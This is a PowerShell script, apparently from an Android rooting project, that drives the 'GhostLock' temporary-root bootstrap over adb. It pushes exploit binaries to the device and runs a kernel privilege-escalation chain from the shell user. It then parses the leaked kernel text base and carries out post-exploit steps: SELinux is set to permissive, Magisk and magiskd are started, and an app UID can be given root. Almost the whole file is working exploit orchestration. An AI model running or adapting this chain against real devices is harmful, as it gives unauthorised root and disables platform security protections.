# oneclick.ps1 — host side of the GhostLock temporary-root bootstrap.
#
# What it does (in order, aborting on the first failed gate):
#   1. verifies adb + device, stages the payload into /data/local/tmp/gl305
#   2. starts a keeper PTY and runs the frozen chain as uid 2000
#   3. parses text= / ROOT_BROKER_REFRESH from the chain output
#   4. runs glboot.sh in the rooted shell: permissive -> tmpfs -> Magisk -> magiskd
#   5. optionally authorises one app UID (e.g. MT Manager) and prints the receipt
#
# usage:
#   .\oneclick.ps1                       # root + Magisk
#   .\oneclick.ps1 -GrantUid 10236       # root + Magisk + authorise that UID
#   .\oneclick.ps1 -Attempts 3 -Reboot   # retry chain, rebooting between attempts
#   .\oneclick.ps1 -Rollback             # stop magiskd, restore policy
#
# Every kernel write is reversible; nothing is written to any partition.

[CmdletBinding()]
param(
    [string]$Adb = 'C:\Users\<user>\Documents\Codex\2026-10-04\di\work\platform-tools\adb.exe',
    [string]$Serial = '<DEVICE_SERIAL>',
    [int]$GrantUid = 0,
    [int]$Attempts = 2,
    [switch]$Reboot,
    [switch]$Rollback
)

$ErrorActionPreference = 'Stop'
$repo = Split-Path -Parent (Split-Path -Parent $PSScriptRoot)
$payload = @{
    'gl_candidate' = Join-Path $repo 'build\tas305_gl305_aliasdiag_20261205'
    'krw_client'   = Join-Path $repo 'build\krw_client'
    'sid_probe'    = Join-Path $repo 'build\sid_probe_c68b71c0'
    'mountprobe'   = Join-Path $repo 'build\mountprobe_c68b71c0'
    'glboot.sh'    = Join-Path $PSScriptRoot 'glboot.sh'
    'glroot.sh'    = Join-Path $PSScriptRoot 'glroot.sh'
}
$remote = '/data/local/tmp/gl305'
$keeperExe = Join-Path $repo 'tools\host_session_keeper\build\Tas305AdbKeeper.exe'
$sessions = Join-Path $repo 'analysis\live_sessions'

function Assert-File([string]$path) {
    if (-not (Test-Path -LiteralPath $path -PathType Leaf)) {
        throw "missing input: $path"
    }
}

function Invoke-Adb([string[]]$argv) {
    $out = & $Adb -s $Serial @argv 2>&1
    return ($out | Out-String)
}

function Get-BootId {
    $v = Invoke-Adb @('shell', 'cat /proc/sys/kernel/random/boot_id')
    return $v.Trim()
}

function Wait-Device([int]$seconds = 180) {
    $deadline = (Get-Date).AddSeconds($seconds)
    while ((Get-Date) -lt $deadline) {
        $list = (& $Adb devices 2>&1 | Out-String)
        if ($list -match "$Serial\s+device") { return $true }
        Start-Sleep -Seconds 3
    }
    return $false
}

Assert-File $Adb
Assert-File $keeperExe
$payload.GetEnumerator() | ForEach-Object { Assert-File $_.Value }

$devices = (& $Adb devices 2>&1 | Out-String)
if ($devices -notmatch "$Serial\s+device") {
    if (-not (Wait-Device 30)) { throw "device $Serial not attached (adb devices)" }
}
$boot = Get-BootId
Write-Host "[boot] $boot"

# ---- 0. Rollback-only mode ---------------------------------------------------
if ($Rollback) {
    $rootScript = Get-Content -LiteralPath $payload['glroot.sh'] -Raw
    Invoke-Adb @('shell', "cat > $remote/glroot.sh.tmp <<'EOF'`n$rootScript`nEOF; mv $remote/glroot.sh.tmp $remote/glroot.sh; chmod 0755 $remote/glroot.sh") | Out-Null
    Write-Host (Invoke-Adb @('shell', "$remote/krw_client read 0x0 1; $remote/sid_probe --avcflush 0x0; true"))
    Write-Host "[rollback] run inside a root shell: sh $remote/glroot.sh rollback"
    return
}

# ---- 1. stage payload --------------------------------------------------------
Invoke-Adb @('shell', "mkdir -p $remote; chmod 0777 $remote") | Out-Null
foreach ($entry in $payload.GetEnumerator()) {
    if ($entry.Value -like '*.sh') {
        $text = Get-Content -LiteralPath $entry.Value -Raw
        $text = $text -replace "`r`n", "`n"
        $b64 = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($text))
        Invoke-Adb @('shell', "echo $b64 | base64 -d > $remote/$($entry.Key); chmod 0755 $remote/$($entry.Key)") | Out-Null
    } else {
        & $Adb -s $Serial push $entry.Value "$remote/$($entry.Key)" | Out-Null
        Invoke-Adb @('shell', "chmod 0755 $remote/$($entry.Key)") | Out-Null
    }
    Write-Host "[stage] $($entry.Key)"
}
# the device-side scripts expect /data/local/tmp/gl305 as their working dir
Invoke-Adb @('shell', "ln -sf /data/local/tmp/magisk-v31.1-b6fedcbc/busybox $remote/busybox 2>/dev/null; true") | Out-Null

# ---- 2. chain ----------------------------------------------------------------
$pipe = 'tas305_gl_' + [Guid]::NewGuid().ToString('N').Substring(0, 8)
$sessionDir = Join-Path $sessions $boot
New-Item -ItemType Directory -Force -Path $sessionDir | Out-Null
$log = Join-Path $sessionDir 'keeper_oneclick.log'
$state = Join-Path $sessionDir 'keeper_oneclick.state'
Start-Process -FilePath $keeperExe -ArgumentList @(
    'serve', '--adb', $Adb, '--serial', $Serial, '--pipe', $pipe, '--log', $log, '--state', $state
) -WindowStyle Hidden
Start-Sleep -Seconds 6
. ([scriptblock]::Create((Get-Content -LiteralPath (Join-Path $repo 'tools\host_session_keeper\ks_logged.inc.ps1') -Raw)))

$textBase = $null
for ($attempt = 1; $attempt -le $Attempts; $attempt++) {
    Write-Host "[chain] attempt $attempt/$Attempts"
    $out = Invoke-KeeperRun -Command "cd $remote && ./gl_candidate 2>&1 | grep -a -E 'FINAL_BIND|ROOT_BROKER_REFRESH|phase=arm|FINAL_PRE_REQUEUE_ABORT'" `
        -PipeName $pipe -LogPath $log -WaitMs 230000
    $joined = ($out | Out-String)
    if ($joined -match 'text=(0x[0-9a-fA-F]+)') { $textBase = $Matches[1] }
    if ($joined -match 'phase=arm ok=1' -and $textBase) {
        Write-Host "[chain] ok text_base=$textBase"
        break
    }
    Write-Host "[chain] failed (no phase=arm)"
    if ($Reboot -and $attempt -lt $Attempts) {
        Invoke-Adb @('reboot') | Out-Null
        Start-Sleep -Seconds 20
        if (-not (Wait-Device 240)) { throw 'device did not come back after reboot' }
        Start-Sleep -Seconds 25
        $boot = Get-BootId
        Write-Host "[boot] $boot (after reboot)"
        $sessionDir = Join-Path $sessions $boot
        New-Item -ItemType Directory -Force -Path $sessionDir | Out-Null
        $log = Join-Path $sessionDir 'keeper_oneclick.log'
        $pipe = 'tas305_gl_' + [Guid]::NewGuid().ToString('N').Substring(0, 8)
        Start-Process -FilePath $keeperExe -ArgumentList @(
            'serve', '--adb', $Adb, '--serial', $Serial, '--pipe', $pipe, '--log', $log,
            '--state', (Join-Path $sessionDir 'keeper_oneclick.state')
        ) -WindowStyle Hidden
        Start-Sleep -Seconds 6
        $textBase = $null
    }
}
if (-not $textBase) { throw 'chain did not report text_base' }

# ---- 3. post-exploit bootstrap ----------------------------------------------
$grant = if ($GrantUid -gt 0) { " $GrantUid" } else { '' }
Write-Host '[boot] permissive -> tmpfs -> Magisk -> magiskd'
$bootOut = Invoke-KeeperRun -Command "sh $remote/glboot.sh $textBase$grant" -PipeName $pipe -LogPath $log -WaitMs 200000
Write-Host (($bootOut | Out-String))

$receipt = Invoke-Adb @('shell', "cat $remote/glboot_receipt.txt")
Write-Host '----- receipt -----'
Write-Host $receipt
if ($receipt -notmatch 'GLBOOT_OK') { throw 'glboot reported failure; see receipt above' }

# ---- 4. summary --------------------------------------------------------------
$status = Invoke-Adb @('shell', "echo boot=$boot; echo magiskd=$(pidof magiskd); /debug_ramdisk/magisk -v; /debug_ramdisk/su -c id | head -1")
Write-Host '----- status -----'
Write-Host $status
Write-Host "OK: temporary root active on boot $boot (text_base=$textBase)"
